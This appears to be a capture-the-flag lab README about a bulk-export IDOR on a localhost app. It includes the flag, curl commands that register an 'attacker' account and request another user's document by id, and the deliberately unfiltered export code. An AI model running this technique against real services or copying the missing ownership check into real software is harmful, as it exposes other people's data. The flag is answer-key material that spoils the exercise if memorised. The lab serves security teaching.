# Blind / Bulk IDOR — Easy

**Category:** 05-idor
**Flag:** `FLAG{blind_bulk_idor_easy_ok}`

## Objective

The bulk-export feature fetches several documents in one request.
"Several" includes other people's.

## Run

```bash
./run.sh   # port 13601
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13601/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13601/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:13601/api/documents/export \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"ids\":[$MYID,1]}"
```

## The Bug

```js
const result = ids.map((id) => documents.find((d) => d.id === id)).filter(Boolean);  // 🚨 no ownership filter
res.json({ documents: result });
```

List your own id alongside anyone else's and get both back, full
content included. Bulk/export endpoints are a classic IDOR blind spot
— the single-object endpoint got the ownership check; the "export
everything" endpoint, added later, didn't.
